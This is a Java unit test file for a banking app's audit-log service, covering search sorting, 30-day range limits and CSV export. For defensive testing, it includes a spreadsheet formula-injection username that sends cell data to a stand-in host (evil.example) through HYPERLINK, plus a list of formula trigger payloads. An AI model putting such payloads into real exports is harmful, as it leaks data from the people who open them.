package zw.co.innbucks.online.banking.service.impl;

import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Nested;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.extension.ExtendWith;
import org.mockito.ArgumentCaptor;
import org.mockito.Mock;
import org.mockito.junit.jupiter.MockitoExtension;
import org.springframework.data.domain.Page;
import org.springframework.data.domain.PageImpl;
import org.springframework.data.domain.PageRequest;
import org.springframework.data.domain.Pageable;
import org.springframework.data.domain.Sort;
import org.springframework.data.jpa.domain.Specification;
import zw.co.innbucks.core.exception.ValidationException;
import zw.co.innbucks.online.banking.domain.dto.AuditSearchCriteria;
import zw.co.innbucks.online.banking.domain.enums.AuditAction;
import zw.co.innbucks.online.banking.domain.enums.AuditResult;
import zw.co.innbucks.online.banking.domain.model.AuditLog;
import zw.co.innbucks.online.banking.repository.AuditLogRepository;

import java.nio.charset.StandardCharsets;
import java.time.LocalDate;
import java.time.LocalDateTime;
import java.util.List;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;
import static org.mockito.ArgumentMatchers.any;
import static org.mockito.Mockito.verify;
import static org.mockito.Mockito.when;

@ExtendWith(MockitoExtension.class)
class AuditServiceImplTest {

	@Mock
	private AuditLogRepository auditLogRepository;

	private AuditServiceImpl service;

	@BeforeEach
	void setUp() {

		service = new AuditServiceImpl(auditLogRepository);
	}

	private AuditLog auditLog(AuditAction action, String details) {

		return AuditLog.builder()
				.action(action)
				.category(action.getCategory())
				.result(AuditResult.SUCCESS)
				.username("john.doe")
				.userFullName("John Doe")
				.participantName("ABC Holdings")
				.resourceType("Transaction")
				.resourceId("txn-1")
				.ipAddress("192.168.1.100")
				.details(details)
				.created(LocalDateTime.now())
				.build();
	}

	@SuppressWarnings("unchecked")
	private void repositoryReturns(AuditLog... auditLogs) {

		when(auditLogRepository.findAll(any(Specification.class), any(Pageable.class)))
				.thenReturn(new PageImpl<>(List.of(auditLogs)));
	}

	@Nested
	@DisplayName("search()")
	class Search {

		@Test
		@DisplayName("results come back newest first — an auditor reads down from what just happened")
		@SuppressWarnings("unchecked")
		void sortsNewestFirst() {

			repositoryReturns(auditLog(AuditAction.LOGIN_SUCCESS, null));

			service.search(AuditSearchCriteria.builder().build(), PageRequest.of(0, 50));

			var pageable = ArgumentCaptor.forClass(Pageable.class);
			verify(auditLogRepository).findAll(any(Specification.class), pageable.capture());

			assertThat(pageable.getValue().getSort().getOrderFor("created"))
					.isNotNull()
					.extracting(Sort.Order::getDirection)
					.isEqualTo(Sort.Direction.DESC);
		}

		@Test
		@DisplayName("a window wider than 30 days is refused rather than quietly scanning every partition")
		void refusesAnOversizedDateRange() {

			var criteria = AuditSearchCriteria.builder()
					.fromDate(LocalDate.now().minusDays(90))
					.toDate(LocalDate.now())
					.build();

			assertThatThrownBy(() -> service.search(criteria, PageRequest.of(0, 50)))
					.isInstanceOf(ValidationException.class)
					.hasMessageContaining("30 days");
		}

		@Test
		@DisplayName("exactly 30 days is allowed — the limit is a ceiling, not a fence one day short")
		void allowsExactlyTheMaximumRange() {

			repositoryReturns(auditLog(AuditAction.LOGIN_SUCCESS, null));

			var criteria = AuditSearchCriteria.builder()
					.fromDate(LocalDate.now().minusDays(AuditSearchCriteria.MAX_RANGE_DAYS))
					.toDate(LocalDate.now())
					.build();

			assertThat(service.search(criteria, PageRequest.of(0, 50))).isNotNull();
		}

		@Test
		@DisplayName("no dates means the last week, not the whole table")
		void defaultsToTheLastWeek() {

			var criteria = AuditSearchCriteria.builder().build();

			assertThat(criteria.from().toLocalDate())
					.isEqualTo(LocalDate.now().minusDays(AuditSearchCriteria.DEFAULT_RANGE_DAYS));
			assertThat(criteria.exceedsMaxRange()).isFalse();
		}
	}

	@Nested
	@DisplayName("exportCsv()")
	class Export {

		private String csv(AuditLog... auditLogs) {

			repositoryReturns(auditLogs);
			return new String(service.exportCsv(AuditSearchCriteria.builder().build()), StandardCharsets.UTF_8);
		}

		@Test
		@DisplayName("the export carries a header row and one row per record")
		void writesHeaderAndRows() {

			String output = csv(auditLog(AuditAction.LOGIN_SUCCESS, null));

			assertThat(output).startsWith("When,Action,Category,Result,User");
			assertThat(output).contains("LOGIN_SUCCESS").contains("john.doe").contains("192.168.1.100");
		}

		@Test
		@DisplayName("the JSON details column is quoted — unquoted, its commas would shear every row apart")
		void quotesTheJsonDetailsColumn() {

			String output = csv(auditLog(AuditAction.TRANSACTION_INITIATED,
					"{\"amount\":1.50,\"currency\":\"USD\"}"));

			// The embedded quotes are doubled per RFC 4180, and the whole value sits in one field.
			assertThat(output).contains("\"{\"\"amount\"\":1.50,\"\"currency\"\":\"\"USD\"\"}\"");
		}

		/**
		 * The export is built out of strings an attacker chooses — the username on a LOGIN_FAILED row is
		 * whatever was typed into the login box by someone who never had to authenticate — and it is
		 * opened, by definition, on the workstation of the auditor investigating them. Quoting alone does
		 * NOT stop a spreadsheet evaluating a cell; only neutralising the leading character does.
		 */
		@Test
		@DisplayName("a formula in an attacker-chosen username is neutralised, not handed to the auditor's Excel")
		void neutralisesSpreadsheetFormulas() {

			var attack = auditLog(AuditAction.LOGIN_FAILED, null);
			attack.setUsername("=HYPERLINK(\"http://evil.example/?d=\"&A2,\"Open\")");

			String output = csv(attack);

			// The cell is prefixed so the spreadsheet reads it as text. The payload is still legible to a
			// human reading the record — it is evidence — it just no longer executes.
			assertThat(output).contains("\"'=HYPERLINK(");
			assertThat(output).doesNotContain("\"=HYPERLINK(");
		}

		@Test
		@DisplayName("every formula trigger character is neutralised, not just the equals sign")
		void neutralisesEveryFormulaTrigger() {

			for (String payload : List.of("=cmd", "+cmd", "-cmd", "@cmd")) {
				var attack = auditLog(AuditAction.LOGIN_FAILED, null);
				attack.setUsername(payload);

				assertThat(csv(attack))
						.as("%s must not be left evaluable", payload)
						.contains("\"'" + payload + "\"");
			}
		}

		@Test
		@DisplayName("an ordinary value is not mangled by the formula guard")
		void leavesOrdinaryValuesAlone() {

			String output = csv(auditLog(AuditAction.LOGIN_SUCCESS, null));

			assertThat(output).contains("\"john.doe\"");
		}

		@Test
		@DisplayName("a null column exports as empty, not as the word null")
		void writesEmptyForNulls() {

			String output = csv(auditLog(AuditAction.LOGIN_SUCCESS, null));

			assertThat(output).doesNotContain("null");
		}

		@Test
		@DisplayName("an oversized range is refused on export too — not just on screen")
		void refusesAnOversizedDateRange() {

			var criteria = AuditSearchCriteria.builder()
					.fromDate(LocalDate.now().minusDays(60))
					.toDate(LocalDate.now())
					.build();

			assertThatThrownBy(() -> service.exportCsv(criteria))
					.isInstanceOf(ValidationException.class);
		}
	}
}
